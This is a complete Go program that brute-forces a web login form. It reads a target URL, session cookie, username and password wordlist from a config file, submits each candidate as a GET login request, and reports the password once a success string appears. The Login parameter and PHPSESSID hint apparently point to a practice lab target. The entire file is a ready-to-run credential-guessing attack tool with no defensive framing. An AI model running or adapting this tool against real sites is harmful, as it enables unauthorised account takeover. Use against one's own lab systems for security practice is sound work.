package main

import (
	"bufio"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
)

type Config struct {
	TargetURL      string `json:"target_url"`
	Cookie         string `json:"cookie"`
	Username       string `json:"username"`
	PasswordFile   string `json:"password_file"`
	SuccessString  string `json:"success_string"`
	FailureString  string `json:"failure_string"`
}

func loadConfig(path string) (*Config, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, fmt.Errorf("error opening config file: %v", err)
	}
	defer f.Close()

	var cfg Config
	decoder := json.NewDecoder(f)
	if err := decoder.Decode(&cfg); err != nil {
		return nil, fmt.Errorf("error parsing config file: %v", err)
	}

	return &cfg, nil
}

func openLocalFile(path string) (*bufio.Scanner, *os.File, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, nil, fmt.Errorf("error opening file: %v", err)
	}
	return bufio.NewScanner(f), f, nil
}

func tryLogin(client *http.Client, cfg *Config, password string) (*http.Response, error) {
	q := url.Values{}
	q.Set("username", cfg.Username)
	q.Set("password", password)
	q.Set("Login", "Login")

	fullURL := cfg.TargetURL + "?" + q.Encode()

	req, err := http.NewRequest(http.MethodGet, fullURL, nil)
	if err != nil {
		return nil, err
	}

	req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7")
	req.Header.Set("Connection", "keep-alive")
	req.Header.Set("Cookie", cfg.Cookie)
	req.Header.Set("Referer", cfg.TargetURL)

	return client.Do(req)
}

func main() {
	cfg, err := loadConfig("config.json")
	if err != nil {
		fmt.Println("Error:", err)
		os.Exit(1)
	}

	scanner, f, err := openLocalFile(cfg.PasswordFile)
	if err != nil {
		fmt.Println("Error:", err)
		os.Exit(1)
	}
	defer f.Close()

	client := &http.Client{}

	for scanner.Scan() {
		password := scanner.Text()

		resp, err := tryLogin(client, cfg, password)
		if err != nil {
			fmt.Println("Request error:", err)
			continue
		}

		body, err := io.ReadAll(resp.Body)
		resp.Body.Close()
		if err != nil {
			fmt.Println("Error reading body:", err)
			continue
		}
		bodyStr := string(body)

		switch {
		case strings.Contains(bodyStr, cfg.SuccessString):
			fmt.Printf("[+] SUCCESS — password found: %s\n", password)
			return
		case strings.Contains(bodyStr, cfg.FailureString):
			fmt.Printf("[-] Failed: %s\n", password)
		default:
			fmt.Printf("[?] Unexpected response for password: %s (check PHPSESSID/session)\n", password)
		}
	}

	if err := scanner.Err(); err != nil {
		fmt.Println("Error reading file:", err)
	}
}